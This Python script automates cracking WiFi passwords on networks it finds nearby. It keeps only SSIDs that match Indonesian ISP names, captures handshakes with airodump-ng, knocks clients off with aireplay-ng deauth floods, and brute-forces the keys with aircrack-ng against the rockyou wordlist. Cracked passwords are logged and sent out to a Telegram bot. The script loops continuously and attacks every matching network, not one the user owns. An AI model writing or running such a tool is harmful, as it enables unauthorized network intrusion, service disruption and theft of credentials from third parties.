import os
import subprocess
import threading
import requests
import json
import time

# Config
WORDLIST = "wordlists/rockyou.txt"
CAPTURE_FOLDER = "captures"
LOG_FILE = "logs/cracked_wifi_log.txt"
OUI_LOOKUP_URL = "https://api.macvendors.com/"
TARGET_KEYWORDS = ["Indihome", "Biznet", "Gratis", "MyRepublic"]

# Auto scan SSID (Windows/Linux support)
def scan_networks():
    networks = []
    if os.name == 'nt':
        result = subprocess.run(["netsh", "wlan", "show", "networks", "mode=bssid"], capture_output=True, text=True)
        ssid, bssid = None, None
        for line in result.stdout.splitlines():
            if "SSID" in line:
                ssid = line.split(":")[-1].strip()
            elif "BSSID" in line:
                bssid = line.split(":")[-1].strip()
                if ssid and bssid:
                    networks.append((ssid, bssid))
    else:
        result = subprocess.run(["sudo", "iwlist", "wlan0", "scan"], capture_output=True, text=True)
        ssid, bssid = None, None
        for line in result.stdout.splitlines():
            if "ESSID" in line:
                ssid = line.split(":")[-1].replace('"', '').strip()
            elif "Address" in line:
                bssid = line.split(" ")[-1].strip()
                if ssid and bssid:
                    networks.append((ssid, bssid))
    return networks

# OUI Lookup - vendor detection
def get_vendor(mac):
    try:
        response = requests.get(f"{OUI_LOOKUP_URL}{mac}")
        if response.status_code == 200:
            return response.text
    except:
        pass
    return "Unknown Vendor"

# Auto capture handshake
def capture_handshake(ssid, interface):
    if os.name == 'nt':
        file_path = f"{CAPTURE_FOLDER}/{ssid}_handshake.pcap"
        subprocess.Popen(["wireshark", "-i", interface, "-k", "-w", file_path])
    else:
        file_path = f"{CAPTURE_FOLDER}/{ssid}_handshake.cap"
        subprocess.Popen(["sudo", "airodump-ng", "-c", "6", "--bssid", ssid, "-w", file_path, interface])
    return file_path

# Deauth attack (Linux only)
def send_deauth(bssid, interface):
    if os.name != 'nt':
        subprocess.run(["sudo", "aireplay-ng", "--deauth", "50", "-a", bssid, interface])

# Bruteforce crack
def crack_handshake(ssid, bssid, capture_file):
    cmd = ["aircrack-ng", "-w", WORDLIST, "-b", bssid, capture_file]
    process = subprocess.Popen(cmd, stdout=subprocess.PIPE, text=True)

    for line in process.stdout:
        print(f"[{ssid}] {line.strip()}")
        if "KEY FOUND!" in line:
            password = line.split("[")[1].split("]")[0]
            log_password(ssid, password)

# Log sukses
def log_password(ssid, password):
    with open(LOG_FILE, "a") as log:
        log.write(f"{ssid}: {password}\n")
    print(f"[+] SUCCESS: {ssid} - {password}")
    send_notification(f"WiFi Cracked: {ssid} - {password}")

# Kirim notifikasi (Telegram optional)
def send_notification(message):
    TELEGRAM_API = "https://api.telegram.org/bot<TOKEN>/sendMessage"
    CHAT_ID = "<YOUR_CHAT_ID>"
    data = {"chat_id": CHAT_ID, "text": message}
    requests.post(TELEGRAM_API, data=data)

# Full workflow per target
def attack_target(ssid, bssid, interface):
    vendor = get_vendor(bssid[:8])
    print(f"[+] Target: {ssid} ({vendor})")

    if not any(keyword.lower() in ssid.lower() for keyword in TARGET_KEYWORDS):
        print(f"[-] Skipping {ssid}, not in target keywords.")
        return

    file_path = capture_handshake(ssid, interface)
    time.sleep(10)
    send_deauth(bssid, interface)
    time.sleep(10)

    crack_handshake(ssid, bssid, file_path)

# Main loop
def main():
    os.makedirs(CAPTURE_FOLDER, exist_ok=True)
    os.makedirs("logs", exist_ok=True)

    interface = "wlan0" if os.name != 'nt' else input("[?] WiFi Interface (Windows netsh name): ")

    while True:
        networks = scan_networks()
        threads = []

        for ssid, bssid in networks:
            t = threading.Thread(target=attack_target, args=(ssid, bssid, interface))
            threads.append(t)
            t.start()

        for t in threads:
            t.join()

        print("[*] Scan cycle complete. Waiting before next scan...")
        time.sleep(60)

if __name__ == "__main__":
    main()
